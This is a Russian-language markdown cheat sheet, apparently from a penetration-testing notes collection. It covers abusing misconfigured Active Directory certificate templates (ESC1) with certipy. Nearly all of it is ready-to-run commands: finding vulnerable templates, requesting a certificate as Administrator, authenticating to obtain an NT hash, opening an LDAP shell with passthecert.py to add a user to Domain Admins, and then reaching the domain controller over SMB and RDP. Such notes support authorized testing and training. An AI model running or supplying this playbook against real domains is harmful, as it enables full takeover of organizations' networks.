[← назад](README.md)

# ADCS — certipy (ESC1 и связанные техники)

## Поиск уязвимых шаблонов сертификатов
```bash
certipy-ad find -u '<user>@<domain>' -p '<password>' -dc-ip <dc-ip> \
  -vulnerable -stdout -debug
```
Ищем в выводе флаги вроде `ESC1` (шаблон позволяет указывать произвольный
`SAN`/UPN при низких требованиях к enrollment-правам).

## Запрос сертификата с произвольным UPN (ESC1)
```bash
certipy-ad req -u '<user>@<domain>' -p '<password>' \
  -ca <CA-name> -target <ca-server-fqdn> -dc-ip <dc-ip> \
  -template <VulnerableTemplate> \
  -upn 'Administrator@<domain>'
```
Если нужно подтвердить привязку к конкретному SID:
```bash
  -sid 'S-1-5-21-...-500'
```

## Аутентификация с полученным сертификатом
```bash
certipy-ad auth -pfx administrator.pfx -dc-ip <dc-ip>
```
Если `auth` не выдаёт NT-хэш напрямую (UPN не мапится на объект) — пробовать
`passthecert.py`:
```bash
python3 passthecert.py -action modify_user -crt admin.crt -key admin.key \
  -target <target_user> -elevate -domain <domain> -dc-host <dc-ip>

# или получить интерактивный LDAP-шелл поверх сертификата:
python3 passthecert.py -action ldap-shell -crt admin.crt -key admin.key \
  -target <target_user> -elevate -domain <domain> -dc-host <dc-ip>
#   внутри ldap-shell:
#   add_user_to_group <target_user> "Domain Admins"
```

## После получения членства в Domain Admins
```bash
nxc smb <dc-ip> -u '<target_user>' -p '<password>' --shares
xfreerdp /v:<dc-ip> /u:<target_user> /p:'<password>'
```
